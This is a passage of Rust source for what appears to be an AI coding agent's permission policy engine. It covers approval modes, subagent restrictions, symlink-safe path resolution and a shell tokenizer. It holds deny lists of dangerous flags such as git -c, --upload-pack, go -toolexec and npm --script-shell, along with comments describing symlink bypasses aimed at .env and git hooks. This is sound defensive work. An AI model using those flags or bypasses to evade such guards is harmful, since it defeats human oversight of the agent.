                        bypassed: false,
                    };
                }
                PolicyVerdict::Deny { reason } => {
                    if first_deny.is_none() {
                        first_deny = Some((policy.name().to_owned(), reason));
                    }
                }
                other @ (PolicyVerdict::Allow | PolicyVerdict::Ask { .. }) => {
                    if first_verdict.is_none() {
                        first_verdict = Some((policy.name().to_owned(), other));
                    }
                }
            }
        }

        let eval = self.resolve_verdict(ctx, first_deny, first_verdict);

        // 9. 非交互式护栏（如子代理）：防止 Ask 无人应答导致挂死。
        if self.non_interactive
            && let PolicyDecision::Ask { reason } = eval.decision
        {
            return PolicyEvaluation {
                decision: PolicyDecision::Deny {
                    reason: format!(
                        "non-interactive execution cannot prompt for approval: {reason}"
                    ),
                },
                matched_policy: eval.matched_policy,
                bypassed: false,
            };
        }

        eval
    }

    #[allow(clippy::too_many_lines)]
    fn resolve_verdict(
        &self,
        ctx: &PolicyContext<'_>,
        first_deny: Option<(String, String)>,
        first_verdict: Option<(String, PolicyVerdict)>,
    ) -> PolicyEvaluation {
        // 3. DangerouslyBypassAll：跳过普通 Deny 与 Ask（HardDeny 已在步骤 1 拦截）。
        if self.mode == PolicyMode::DangerouslyBypassAll {
            let bypassed = first_deny.is_some()
                || matches!(first_verdict, Some((_, PolicyVerdict::Ask { .. })))
                || (first_verdict.is_none() && self.default_action != PolicyAction::Allow);
            return PolicyEvaluation {
                decision: PolicyDecision::Allow,
                matched_policy: "mode:dangerously_bypass_all".to_owned(),
                bypassed,
            };
        }

        // 4. 软 Deny 在非全量 Bypass 模式下始终拒绝。
        if let Some((policy_name, reason)) = first_deny {
            return PolicyEvaluation {
                decision: PolicyDecision::Deny { reason },
                matched_policy: policy_name,
                bypassed: false,
            };
        }

        // 4.5. 只读规划模式：位于会话放行之前，即使此前授权过写工具也严格限制为只读/纯计算，
        // 同时仅允许 `spawn_subagent` 的只读调研调用（`read_only` 省略时按默认 `true` 处理，
        // 显式 `false`、非布尔值或其他子代理工具一律拒绝）。
        let is_read_only_spawn_subagent = ctx.spec.capability == CapabilityKind::Subagent
            && ctx.spec.name == "spawn_subagent"
            && ctx
                .input
                .get("read_only")
                .is_none_or(|v| v.as_bool() == Some(true));
        let allowed_in_plan = matches!(
            ctx.spec.capability,
            CapabilityKind::Pure | CapabilityKind::FsRead
        ) || is_read_only_spawn_subagent;
        if self.mode == PolicyMode::Plan && !allowed_in_plan {
            return PolicyEvaluation {
                decision: PolicyDecision::Deny {
                    reason: "plan mode is read-only; switch mode (e.g. /mode standard or /mode auto-edit) to modify files or run commands".to_owned(),
                },
                matched_policy: "mode:plan".to_owned(),
                bypassed: false,
            };
        }

        let is_protected_path_ask = matches!(
            first_verdict,
            Some((ref name, PolicyVerdict::Ask { .. })) if name == "protected-paths"
        );

        // 5. 会话级放行（工具级与细粒度模式级；绝不跳过 protected-paths 敏感凭据读取确认）。
        if !is_protected_path_ask {
            if self.session_approved_tools.contains(&ctx.spec.name) {
                return PolicyEvaluation {
                    decision: PolicyDecision::Allow,
                    matched_policy: "session-approval".to_owned(),
                    bypassed: false,
                };
            }
            if let Some(patterns) = self.session_approved_patterns.get(&ctx.spec.name)
                && patterns
                    .iter()
                    .any(|pattern| matches_session_approval_pattern(ctx, pattern))
            {
                return PolicyEvaluation {
                    decision: PolicyDecision::Allow,
                    matched_policy: "session-approval-pattern".to_owned(),
                    bypassed: false,
                };
            }
        }

        // 6. AutoEdit 模式自动放行工作区常规读写（不跳过 protected-paths 敏感凭据读取确认）。
        if self.mode == PolicyMode::AutoEdit
            && matches!(
                ctx.spec.capability,
                CapabilityKind::FsRead | CapabilityKind::FsWrite
            )
            && !is_protected_path_ask
        {
            return PolicyEvaluation {
                decision: PolicyDecision::Allow,
                matched_policy: "mode:auto_edit".to_owned(),
                bypassed: false,
            };
        }

        // 7. 策略链上首个非 Abstain 的 Allow / Ask。
        if let Some((policy_name, verdict)) = first_verdict {
            return if let PolicyVerdict::Ask { reason } = verdict {
                self.resolve_ask(reason, policy_name)
            } else {
                PolicyEvaluation {
                    decision: PolicyDecision::Allow,
                    matched_policy: policy_name,
                    bypassed: false,
                }
            };
        }

        // 8. 全部策略都 Abstain 时使用默认兜底动作。
        match self.default_action {
            PolicyAction::Allow => PolicyEvaluation {
                decision: PolicyDecision::Allow,
                matched_policy: "default-policy".to_owned(),
                bypassed: false,
            },
            PolicyAction::Ask => self.resolve_ask(
                format!(
                    "tool '{}' requires approval by default policy",
                    ctx.spec.name
                ),
                "default-policy".to_owned(),
            ),
            PolicyAction::Deny => PolicyEvaluation {
                decision: PolicyDecision::Deny {
                    reason: format!("tool '{}' denied by default policy", ctx.spec.name),
                },
                matched_policy: "default-policy".to_owned(),
                bypassed: false,
            },
        }
    }

    fn resolve_ask(&self, reason: String, matched_policy: String) -> PolicyEvaluation {
        if self.mode == PolicyMode::BypassApprovals {
            PolicyEvaluation {
                decision: PolicyDecision::Allow,
                matched_policy: "mode:bypass_approvals".to_owned(),
                bypassed: true,
            }
        } else {
            PolicyEvaluation {
                decision: PolicyDecision::Ask { reason },
                matched_policy,
                bypassed: false,
            }
        }
    }

    /// 为已获审批的可写子代理（`read_only == false`）构造收紧后的隔离策略引擎：
    /// - 继承父引擎的策略链并前置 [`DenyNestedSubagentPolicy`]；
    /// - 清空父会话的交互式放行记录并剥离 `BypassApprovals` / `DangerouslyBypassAll`；
    /// - 允许受控工作区文件编辑（[`PolicyMode::AutoEdit`]，保留所有 `HardDeny` 与 `ProtectedPathPolicy`，
    ///   若父会话处于 [`PolicyMode::Plan`] 则维持只读不越权），并开启 `non_interactive = true`，
    ///   使未入白名单的 Shell / 网络 / 凭据读等 `Ask` 动作直接转为 `Deny`。
    #[must_use]
    pub fn tighten_for_subagent(&self) -> Self {
        let mut policies = Vec::with_capacity(self.policies.len() + 1);
        policies.push(Arc::new(DenyNestedSubagentPolicy) as Arc<dyn Policy>);
        policies.extend(self.policies.iter().cloned());

        let child_mode = if self.mode == PolicyMode::Plan {
            PolicyMode::Plan
        } else {
            PolicyMode::AutoEdit
        };

        Self {
            policies,
            mode: child_mode,
            default_action: self.default_action,
            session_approved_tools: BTreeSet::new(),
            session_approved_patterns: BTreeMap::new(),
            non_interactive: true,
        }
    }

    /// 在 [`PolicyEngine::tighten_for_subagent`] 基础上叠加 [`ReadOnlySubagentPolicy`]，
    /// 硬性禁止任何写入、进程执行或外网调用，使并行调研子代理从构造上满足零副作用。
    #[must_use]
    pub fn tighten_for_subagent_read_only(&self) -> Self {
        let mut tightened = self.tighten_for_subagent();
        tightened.mode = if self.mode == PolicyMode::Plan {
            PolicyMode::Plan
        } else {
            PolicyMode::Standard
        };
        tightened
            .policies
            .insert(1, Arc::new(ReadOnlySubagentPolicy) as Arc<dyn Policy>);
        tightened
    }
}

// =============================================================================
// 4. 辅助匹配与路径提取函数
// =============================================================================

fn extract_candidate_paths(input: &Value) -> Vec<&str> {
    let mut paths = Vec::new();
    for key in [
        "path",
        "file_path",
        "target_path",
        "dir",
        "base_dir",
        "include",
    ] {
        if let Some(s) = input.get(key).and_then(Value::as_str) {
            paths.push(s);
        }
    }
    if let Some(arr) = input.get("paths").and_then(Value::as_array) {
        for item in arr {
            if let Some(s) = item.as_str() {
                paths.push(s);
            }
        }
    }
    paths
}

fn normalize_path_variants(raw_path: &str, workspace_root: &Path) -> Vec<(String, String)> {
    let mut variants = Vec::with_capacity(2);
    let path = Path::new(raw_path);
    let lexical_stripped = if path.is_absolute() {
        path.strip_prefix(workspace_root).unwrap_or(path)
    } else {
        path
    };
    let lexical = extract_rel_and_name(lexical_stripped);
    variants.push(lexical);

    let candidate = if path.is_absolute() {
        path.to_path_buf()
    } else {
        workspace_root.join(path)
    };
    if let Some(resolved_phys) = canonicalize_existing_or_ancestor(&candidate) {
        let canon_root = std::fs::canonicalize(workspace_root).ok();
        let phys_stripped = canon_root
            .as_deref()
            .and_then(|root| resolved_phys.strip_prefix(root).ok())
            .or_else(|| resolved_phys.strip_prefix(workspace_root).ok())
            .unwrap_or(resolved_phys.as_path());
        let phys_pair = extract_rel_and_name(phys_stripped);
        if !variants.contains(&phys_pair) {
            variants.push(phys_pair);
        }
    }

    variants
}

fn extract_rel_and_name(path: &Path) -> (String, String) {
    let mut parts: Vec<String> = Vec::new();
    for comp in path.components() {
        match comp {
            Component::ParentDir => {
                let _ = parts.pop();
            }
            Component::Normal(seg) => {
                parts.push(seg.to_string_lossy().into_owned());
            }
            Component::CurDir | Component::RootDir | Component::Prefix(_) => {}
        }
    }
    let rel = parts.join("/");
    let file_name = parts.last().cloned().unwrap_or_default();
    (rel, file_name)
}

fn canonicalize_existing_or_ancestor(candidate: &Path) -> Option<PathBuf> {
    const MAX_SYMLINK_HOPS: usize = 32;

    if let Ok(canon) = std::fs::canonicalize(candidate) {
        return Some(canon);
    }

    // 通过 components().collect() 规范化尾部 `/` 与 `/.`，
    // 防止攻击者借 `dangling_link/` 或 `dangling_link/.` 绕过 `symlink_metadata`。
    let mut cursor: PathBuf = candidate.components().collect();
    let mut trailing = Vec::new();
    let mut symlink_hops = 0usize;
    loop {
        match std::fs::canonicalize(&cursor) {
            Ok(mut canon_ancestor) => {
                for seg in trailing.into_iter().rev() {
                    canon_ancestor.push(seg);
                }
                return Some(canon_ancestor);
            }
            Err(err) if err.kind() == ErrorKind::NotFound => {
                // 悬空软链接会导致 `canonicalize` 返回 `NotFound`，必须用 `symlink_metadata`
                // 识别并继续追踪其目标，封堵“工作区内悬空软链接指向 `.env`/`.git/hooks`”绕过。
                if let Ok(meta) = std::fs::symlink_metadata(&cursor)
                    && meta.file_type().is_symlink()
                {
                    symlink_hops += 1;
                    if symlink_hops > MAX_SYMLINK_HOPS {
                        return None;
                    }
                    let target = std::fs::read_link(&cursor).ok()?;
                    let mut next = if target.is_absolute() {
                        target
                    } else {
                        cursor
                            .parent()
                            .map_or_else(|| target.clone(), |parent| parent.join(&target))
                    };
                    for seg in trailing.drain(..).rev() {
                        next.push(seg);
                    }
                    cursor = next.components().collect();
                    continue;
                }

                let last = cursor.components().next_back()?;
                match last {
                    Component::Normal(seg) => trailing.push(seg.to_os_string()),
                    Component::CurDir => {}
                    Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                        return None;
                    }
                }
                if !cursor.pop() {
                    return None;
                }
            }
            Err(_) => return None,
        }
    }
}

fn normalize_lexical_abs(path: &Path) -> PathBuf {
    let mut out = PathBuf::new();
    for comp in path.components() {
        match comp {
            Component::CurDir => {}
            Component::ParentDir => {
                let _ = out.pop();
            }
            other => out.push(other.as_os_str()),
        }
    }
    out
}

fn resolve_worktree_git_dirs(workspace_root: &Path) -> Vec<PathBuf> {
    let dot_git = workspace_root.join(".git");
    let Ok(meta) = std::fs::metadata(&dot_git) else {
        return Vec::new();
    };
    if !meta.is_file() || meta.len() > 8_192 {
        return Vec::new();
    }
    let Ok(content) = std::fs::read_to_string(&dot_git) else {
        return Vec::new();
    };
    let Some(raw_gitdir) = content
        .lines()
        .find_map(|line| line.trim().strip_prefix("gitdir:"))
        .map(str::trim)
        .filter(|s| !s.is_empty())
    else {
        return Vec::new();
    };

    let gitdir_candidate = {
        let p = Path::new(raw_gitdir);
        if p.is_absolute() {
            p.to_path_buf()
        } else {
            workspace_root.join(p)
        }
    };
    let gitdir_resolved = canonicalize_existing_or_ancestor(&gitdir_candidate)
        .unwrap_or_else(|| normalize_lexical_abs(&gitdir_candidate));

    let mut dirs = vec![gitdir_resolved.clone()];

    // 检查 git worktree 的 `commondir` 指针（通常指向主仓库的 `.git` 目录）
    let commondir_file = gitdir_resolved.join("commondir");
    if let Ok(common_meta) = std::fs::metadata(&commondir_file)
        && common_meta.is_file()
        && common_meta.len() <= 4_096
        && let Ok(common_raw) = std::fs::read_to_string(&commondir_file)
        && let Some(common_rel) = common_raw.lines().next().map(str::trim)
        && !common_rel.is_empty()
    {
        let common_path = Path::new(common_rel);
        let common_candidate = if common_path.is_absolute() {
            common_path.to_path_buf()
        } else {
            gitdir_resolved.join(common_path)
        };
        let common_resolved = canonicalize_existing_or_ancestor(&common_candidate)
            .unwrap_or_else(|| normalize_lexical_abs(&common_candidate));
        if !dirs.contains(&common_resolved) {
            dirs.push(common_resolved);
        }
    }

    dirs
}

fn matches_worktree_git_dir(
    raw_path: &str,
    workspace_root: &Path,
    worktree_dirs: &[PathBuf],
    allow_regular_git_writes: bool,
) -> Option<&'static str> {
    let path = Path::new(raw_path);
    let candidate = if path.is_absolute() {
        path.to_path_buf()
    } else {
        workspace_root.join(path)
    };
    let resolved = canonicalize_existing_or_ancestor(&candidate)
        .unwrap_or_else(|| normalize_lexical_abs(&candidate));

    for wt_dir in worktree_dirs {
        let Ok(sub) = resolved.strip_prefix(wt_dir) else {
            continue;
        };
        if !allow_regular_git_writes {
            return Some("git worktree gitdir/commondir");
        }
        let (sub_rel, _) = extract_rel_and_name(sub);
        let lower = sub_rel.to_lowercase();
        let is_sensitive_meta = lower.is_empty()
            || lower == "hooks"
            || lower.starts_with("hooks/")
            || lower == "config"
            || lower == "config.worktree"
            || lower == "commondir"
            || lower == "gitdir"
            || lower == "info/attributes"
            || glob_match("modules/*/hooks", &lower)
            || glob_match("modules/*/hooks/*", &lower)
            || glob_match("modules/*/config", &lower)
            || glob_match("worktrees/*/hooks", &lower)
            || glob_match("worktrees/*/hooks/*", &lower)
            || glob_match("worktrees/*/config.worktree", &lower)
            || glob_match("worktrees/*/commondir", &lower)
            || glob_match("worktrees/*/gitdir", &lower);
        if is_sensitive_meta {
            return Some("git worktree protected metadata");
        }
    }
    None
}

fn collapse_whitespace(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut prev_ws = false;
    for ch in input.chars() {
        if ch.is_whitespace() {
            if !prev_ws && !out.is_empty() {
                out.push(' ');
                prev_ws = true;
            }
        } else {
            out.push(ch);
            prev_ws = false;
        }
    }
    if out.ends_with(' ') {
        out.pop();
    }
    out
}

const MAX_SHELL_EVAL_DEPTH: u8 = 16;
const SHELL_DEPTH_EXCEEDED_REASON: &str =
    "shell command nesting depth limit exceeded; blocked for safety";

/// 为需要人工确认的 Shell 类工具建议一个安全的会话级作用域前缀（如 `"cargo test *"`）。
///
/// 安全契约（默认拒绝 + 显式安全工具白名单）：
/// - 仅处理 `shell_exec` 与 `shell_bg_start`；
/// - 含联网请求（`allow_network: true`）、管道/链式操作符（`&&`/`||`/`;`/`|`/`&`/换行）、
///   重定向、变量/命令替换、注释、通配符/波浪号展开、未闭合引号、前置环境变量赋值或路径前缀（`./`、`/`）时，
///   一律返回 `None`；
/// - 仅对显式安全开发/测试/格式化命令白名单及其安全子命令、安全参数生成作用域，
///   杜绝 `git config`/`git push`/`cargo --config`/`timeout`/`make`/`tar`/`python`/`bash` 等被一键放行。
pub fn suggest_session_approval_scope(tool_name: &str, input: &Value) -> Option<String> {
    if !matches!(tool_name, "shell_exec" | "shell_bg_start") {
        return None;
    }
    if input.get("allow_network").and_then(Value::as_bool) == Some(true) {
        return None;
    }
    let raw_cmd = input.get("command").and_then(Value::as_str)?.trim();
    if raw_cmd.is_empty() {
        return None;
    }
    let parsed = tokenize_shell_command(raw_cmd);
    if !parsed.is_single_clean_command() {
        return None;
    }
    let words = &parsed.segments[0].words;
    let prog = words.first()?.as_str();
    // 绝不接受含路径分隔符（如 `./pytest`、`/tmp/evil/pytest`）或 `=` 赋值的首词
    if prog.contains('/') || prog.contains('=') || !is_safe_scope_word(prog) {
        return None;
    }

    // `npm run <script>` / `pnpm run <script>` / `yarn run <script>` / `bun run <script>`
    if matches!(prog, "npm" | "pnpm" | "yarn" | "bun")
        && words.get(1).map(String::as_str) == Some("run")
    {
        let script = words.get(2)?.as_str();
        if !is_safe_scope_word(script) || !scoped_arguments_safe(prog, Some("run"), &words[3..]) {
            return None;
        }
        return Some(format!("{prog} run {script} *"));
    }

    // 显式允许的二词子命令工具
    if let Some(sub) = words.get(1).map(String::as_str)
        && is_allowed_two_word_scope(prog, sub)
    {
        if !scoped_arguments_safe(prog, Some(sub), &words[2..]) {
            return None;
        }
        return Some(format!("{prog} {sub} *"));
    }

    // 显式允许的单词研发测试/检查/格式化工具
    if is_allowed_single_word_scope_program(prog) && scoped_arguments_safe(prog, None, &words[1..])
    {
        return Some(format!("{prog} *"));
    }

    None
}

fn is_safe_scope_word(word: &str) -> bool {
    !word.is_empty()
        && !word.starts_with('-')
        && !word.contains('/')
        && word
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b':'))
}

fn is_allowed_two_word_scope(prog: &str, sub: &str) -> bool {
    if !is_safe_scope_word(sub) {
        return false;
    }
    match prog {
        "cargo" => matches!(
            sub,
            "test" | "check" | "clippy" | "fmt" | "build" | "doc" | "bench" | "metadata" | "tree"
        ),
        "git" => matches!(
            sub,
            "status"
                | "diff"
                | "log"
                | "show"
                | "branch"
                | "rev-parse"
                | "ls-files"
                | "blame"
                | "grep"
                | "add"
                | "commit"
                | "stash"
                | "fetch"
                | "pull"
                | "switch"
                | "tag"
        ),
        "npm" | "pnpm" | "yarn" | "bun" => matches!(
            sub,
            "test" | "lint" | "fmt" | "format" | "typecheck" | "build" | "check"
        ),
        "go" => matches!(
            sub,
            "test" | "vet" | "build" | "fmt" | "doc" | "list" | "mod"
        ),
        "rustup" => matches!(sub, "show" | "which" | "component" | "target"),
        _ => false,
    }
}

fn is_allowed_single_word_scope_program(prog: &str) -> bool {
    matches!(
        prog,
        "pytest"
            | "vitest"
            | "jest"
            | "mocha"
            | "ava"
            | "rspec"
            | "phpunit"
            | "ruff"
            | "eslint"
            | "prettier"
            | "biome"
            | "tsc"
            | "mypy"
            | "pyright"
            | "flake8"
            | "black"
            | "isort"
            | "rustfmt"
            | "gofmt"
            | "golangci-lint"
            | "shellcheck"
            | "hadolint"
    )
}

fn is_valid_session_approval_pattern(pattern: &str) -> bool {
    if pattern.is_empty() || pattern == "*" {
        return false;
    }
    let prefix = pattern.strip_suffix(" *").unwrap_or(pattern).trim();
    if prefix.is_empty() || prefix.contains('*') || prefix.contains('?') || prefix.contains('/') {
        return false;
    }
    let words: Vec<&str> = prefix.split_ascii_whitespace().collect();
    match words.as_slice() {
        [prog] => is_allowed_single_word_scope_program(prog),
        [prog, sub] => is_allowed_two_word_scope(prog, sub),
        [prog, "run", script]
            if matches!(*prog, "npm" | "pnpm" | "yarn" | "bun") && is_safe_scope_word(script) =>
        {
            true
        }
        _ => false,
    }
}

fn scoped_arguments_safe(prog: &str, _subcmd: Option<&str>, rest: &[String]) -> bool {
    for arg in rest {
        // 统一拒绝波浪号展开、绝对路径与父目录穿越参数
        if arg.starts_with('~')
            || arg.starts_with('/')
            || arg.contains("=~/")
            || arg.contains("=/")
            || contains_parent_path_traversal(arg)
        {
            return false;
        }
        if is_dangerous_scoped_arg(prog, arg) {
            return false;
        }
    }
    true
}

fn is_dangerous_scoped_arg(prog: &str, arg: &str) -> bool {
    match prog {
        "cargo" => matches_any_flag(
            arg,
            &[
                "--config",
                "-Z",
                "--manifest-path",
                "--target-dir",
                "--config-path",
            ],
            &["-Z"],
        ),
        "git" => is_dangerous_git_scoped_arg(arg),
        "go" => matches_any_flag(
            arg,
            &["-exec", "-toolexec", "-o", "-modfile", "-overlay"],
            &[],
        ),
        "npm" | "pnpm" | "yarn" | "bun" => matches_any_flag(
            arg,
            &[
                "--script-shell",
                "--userconfig",
                "--globalconfig",
                "--registry",
                "--prefix",
                "-C",
                "--dir",
                "--cwd",
            ],
            &[],
        ),
        "pytest" => matches_any_flag(
            arg,
            &[
                "-c",
                "--config-file",
                "--rootdir",
                "--confcutdir",
                "--basetemp",
                "-o",
                "--override-ini",
                "-p",
            ],
            &[],
        ),
        "eslint" | "prettier" | "ruff" | "mypy" | "pyright" | "tsc" | "biome" => matches_any_flag(
            arg,
            &[
                "-c",
                "--config",
                "--config-file",
                "--plugin",
                "--rulesdir",
                "--resolve-plugins-relative-to",
            ],
            &[],
        ),
        _ => false,
    }
}

fn matches_any_flag(arg: &str, flags: &[&str], short_prefixes: &[&str]) -> bool {
    flags.iter().any(|f| {
        arg == *f
            || arg
                .strip_prefix(f)
                .is_some_and(|rest| rest.starts_with('='))
    }) || short_prefixes.iter().any(|p| arg.starts_with(p))
}

fn is_dangerous_git_scoped_arg(arg: &str) -> bool {
    matches_any_flag(
        arg,
        &[
            "-c",
            "--config-env",
            "--output",
            "--ext-diff",
            "--exec",
            "-x",
            "--git-dir",
            "--work-tree",
            "--upload-pack",
            "--no-verify",
            "-D",
            "-d",
            "--delete",
            "--force",
            "-f",
            "--force-with-lease",
            "--no-index",
            "--textconv",
            "--exec-path",
            "--namespace",
        ],
        &["-c", "-x"],
    ) || arg.contains(":/")
        || arg.contains(":..")
}

fn matches_session_approval_pattern(ctx: &PolicyContext<'_>, pattern: &str) -> bool {
    if ctx.spec.capability != CapabilityKind::ProcessExec {
        return false;
    }
    if ctx.input.get("allow_network").and_then(Value::as_bool) == Some(true) {
        return false;
    }
    if !is_valid_session_approval_pattern(pattern) {
        return false;
    }
    let Some(raw_cmd) = ctx.input.get("command").and_then(Value::as_str) else {
        return false;
    };
    let parsed = tokenize_shell_command(raw_cmd.trim());
    if !parsed.is_single_clean_command() {
        return false;
    }
    let words = &parsed.segments[0].words;
    let Some(first) = words.first() else {
        return false;
    };
    if first.contains('/') || first.contains('=') {
        return false;
    }

    // 严格按词法 token 切片比较，绝不拼接空格字符串（防止带空格参数导致词边界伪造）
    let (prefix_str, allow_extra) = match pattern.strip_suffix(" *") {
        Some(prefix) => (prefix, true),
        None => (pattern, false),
    };
    let prefix_words: Vec<&str> = prefix_str.split_ascii_whitespace().collect();
    if prefix_words.is_empty() || words.len() < prefix_words.len() {
        return false;
    }
    if !allow_extra && words.len() != prefix_words.len() {
        return false;
    }
    if !prefix_words
        .iter()
        .zip(words.iter())
        .all(|(p, w)| w.as_str() == *p)
    {
        return false;
    }

    let subcmd = prefix_words.get(1).copied();
    scoped_arguments_safe(first.as_str(), subcmd, &words[prefix_words.len()..])
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct ShellTokenSegment {
    words: Vec<String>,
    stdin_payloads: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
#[allow(clippy::struct_excessive_bools)]
struct ParsedShellCommand {
    segments: Vec<ShellTokenSegment>,
    has_control_operators: bool,
    has_redirection: bool,
    has_expansion_or_subshell: bool,
    has_quotes: bool,
    has_unclosed_quote: bool,
    has_non_ascii_ws: bool,
    has_comment: bool,
    has_glob_or_tilde: bool,
    depth_exceeded: bool,
}

impl ParsedShellCommand {
    fn is_single_clean_command(&self) -> bool {
        self.segments.len() == 1
            && !self.segments[0].words.is_empty()
            && !self.has_control_operators
            && !self.has_redirection
            && !self.has_expansion_or_subshell
            && !self.has_unclosed_quote
            && !self.has_non_ascii_ws
            && !self.has_comment
            && !self.has_glob_or_tilde
            && !self.depth_exceeded
    }

    fn is_simple_unquoted_literal(&self) -> bool {
        self.is_single_clean_command() && !self.has_quotes
    }
}

#[inline]
fn peek_char(chars: &std::str::Chars<'_>) -> Option<char> {
    chars.clone().next()
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum HeredocTarget {
    CurrentSegment,
    Segment(usize),
    Detached,
}

struct PendingHeredoc {
    delimiter: String,
    strip_tabs: bool,
    quoted: bool,
    target: HeredocTarget,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum NextWordTarget {
    Args,
    DiscardRedir,
    HereString,
}

fn merge_nested_shell(inner: &str, out: &mut ParsedShellCommand, depth: u8) {
    if inner.trim().is_empty() {
        return;
    }
    if depth >= MAX_SHELL_EVAL_DEPTH {
        out.depth_exceeded = true;
        return;
    }
    let sub = tokenize_shell_command_depth(inner, depth + 1);
    if sub.depth_exceeded {
        out.depth_exceeded = true;
    }
    out.segments.extend(sub.segments);
}

/// 零依赖轻量 POSIX Shell 词法切分器：支持单双引号、ANSI-C 引号（`$'...'`）、`$IFS` 分词、
/// 转义与行续接、注释、Heredoc / Here-string 载荷捕获、复合命令/子壳边界、重定向、通配符/波浪号与展开语法。
fn tokenize_shell_command(raw: &str) -> ParsedShellCommand {
    tokenize_shell_command_depth(raw, 0)
}

#[allow(clippy::too_many_lines)]
fn tokenize_shell_command_depth(raw: &str, depth: u8) -> ParsedShellCommand {
    #[derive(Clone, Copy, PartialEq, Eq)]
    enum QuoteState {
        None,
        Single,
        Double,
    }

    let mut out = ParsedShellCommand::default();
    let mut current_words: Vec<String> = Vec::new();
    let mut current_stdin_payloads: Vec<String> = Vec::new();
    let mut current_word = String::new();
    let mut in_word = false;
    let mut word_quoted = false;
    let mut next_word_target = NextWordTarget::Args;
    let mut quote = QuoteState::None;
    let mut pending_heredocs: VecDeque<PendingHeredoc> = VecDeque::new();
    let mut chars = raw.chars();

    let flush_word = |words: &mut Vec<String>,
                      stdin_payloads: &mut Vec<String>,
                      word: &mut String,
                      flag: &mut bool,
                      quoted: &mut bool,
                      target: &mut NextWordTarget| {
        if *flag {
            let taken = std::mem::take(word);
            match *target {
                NextWordTarget::Args => words.push(taken),
                NextWordTarget::DiscardRedir => *target = NextWordTarget::Args,
                NextWordTarget::HereString => {
                    stdin_payloads.push(taken);
                    *target = NextWordTarget::Args;
                }
            }
            *flag = false;
            *quoted = false;
        }
    };
    let flush_segment = |segments: &mut Vec<ShellTokenSegment>,
                         words: &mut Vec<String>,
                         stdin_payloads: &mut Vec<String>,
                         heredocs: &mut VecDeque<PendingHeredoc>| {
        if words.is_empty() {
            stdin_payloads.clear();
            for hd in heredocs.iter_mut() {
                if hd.target == HeredocTarget::CurrentSegment {
                    hd.target = HeredocTarget::Detached;
                }
            }
        } else {
            let seg_idx = segments.len();
            segments.push(ShellTokenSegment {
                words: std::mem::take(words),
                stdin_payloads: std::mem::take(stdin_payloads),
            });
            for hd in heredocs.iter_mut() {
                if hd.target == HeredocTarget::CurrentSegment {
                    hd.target = HeredocTarget::Segment(seg_idx);
                }
            }
        }
    };

    while let Some(ch) = chars.next() {
        match quote {
            QuoteState::Single => {
                if ch == '\'' {
                    quote = QuoteState::None;
                } else {
                    current_word.push(ch);
                }
            }
            QuoteState::Double => match ch {
                '"' => quote = QuoteState::None,
                '\\' => {
                    if peek_char(&chars) == Some('\n') {
                        let _ = chars.next();
                    } else if peek_char(&chars) == Some('\r') {
                        let _ = chars.next();
                        if peek_char(&chars) == Some('\n') {
                            let _ = chars.next();
                        }
                    } else if let Some(next) = chars.next() {
                        if matches!(next, '$' | '`' | '"' | '\\') {
                            current_word.push(next);
                        } else {
                            current_word.push('\\');
                            current_word.push(next);
                        }
                    }
                }
                '$' => {
                    out.has_expansion_or_subshell = true;
                    if peek_char(&chars) == Some('(') {
                        let _ = chars.next();
                        let inner = consume_balanced_parens(&mut chars);
                        current_word.push_str("$(");
                        current_word.push_str(&inner);
                        current_word.push(')');
                        merge_nested_shell(&inner, &mut out, depth);
                    } else if peek_char(&chars) == Some('{') {
                        let _ = chars.next();
                        let brace_body =
                            consume_and_scan_brace_expansion(&mut chars, true, &mut out, depth);
                        current_word.push_str("${");
                        current_word.push_str(&brace_body);
                        current_word.push('}');
                    } else {
                        current_word.push('$');
                    }
                }
                '`' => {
                    out.has_expansion_or_subshell = true;
                    let inner = consume_backtick_inner(&mut chars, true);
                    current_word.push('`');
                    current_word.push_str(&inner);
                    current_word.push('`');
                    merge_nested_shell(&inner, &mut out, depth);
                }
                _ => current_word.push(ch),
            },
            QuoteState::None => match ch {
                '#' if !in_word => {
                    out.has_comment = true;
                    next_word_target = NextWordTarget::Args;
                    for c in chars.by_ref() {
                        if c == '\n' {
                            flush_segment(
                                &mut out.segments,
                                &mut current_words,
                                &mut current_stdin_payloads,
                                &mut pending_heredocs,
                            );
                            out.has_control_operators = true;
                            consume_pending_heredocs(
                                &mut chars,
                                &mut pending_heredocs,
                                &mut out,
                                depth,
                            );
                            break;
                        }
                    }
                }
                '\'' => {
                    out.has_quotes = true;
                    word_quoted = true;
                    in_word = true;
                    quote = QuoteState::Single;
                }
                '"' => {
                    out.has_quotes = true;
                    word_quoted = true;
                    in_word = true;
                    quote = QuoteState::Double;
                }
                '\\' => {
                    out.has_quotes = true;
                    if peek_char(&chars) == Some('\n') {
                        let _ = chars.next();
                    } else if peek_char(&chars) == Some('\r') {
                        let _ = chars.next();
                        if peek_char(&chars) == Some('\n') {
                            let _ = chars.next();
                        }
                    } else {
                        word_quoted = true;
                        in_word = true;
                        if let Some(next) = chars.next() {
                            current_word.push(next);
                        }
                    }
                }
                ' ' | '\t' => {
                    flush_word(
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut current_word,
                        &mut in_word,
                        &mut word_quoted,
                        &mut next_word_target,
                    );
                }
                '\n' | '\r' => {
                    if ch == '\r' && peek_char(&chars) == Some('\n') {
                        let _ = chars.next();
                    }
                    flush_word(
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut current_word,
                        &mut in_word,
                        &mut word_quoted,
                        &mut next_word_target,
                    );
                    flush_segment(
                        &mut out.segments,
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut pending_heredocs,
                    );
                    next_word_target = NextWordTarget::Args;
                    out.has_control_operators = true;
                    consume_pending_heredocs(&mut chars, &mut pending_heredocs, &mut out, depth);
                }
                ';' => {
                    flush_word(
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut current_word,
                        &mut in_word,
                        &mut word_quoted,
                        &mut next_word_target,
                    );
                    flush_segment(
                        &mut out.segments,
                        &mut current_words,
                        &mut current_stdin_payloads,
                        &mut pending_heredocs,
                    );
                    next_word_target = NextWordTarget::Args;
                    out.has_control_operators = true;
                }
                '|' => {
                    flush_word(
                        &mut current_words,
                        &mut current_stdin_payloads,
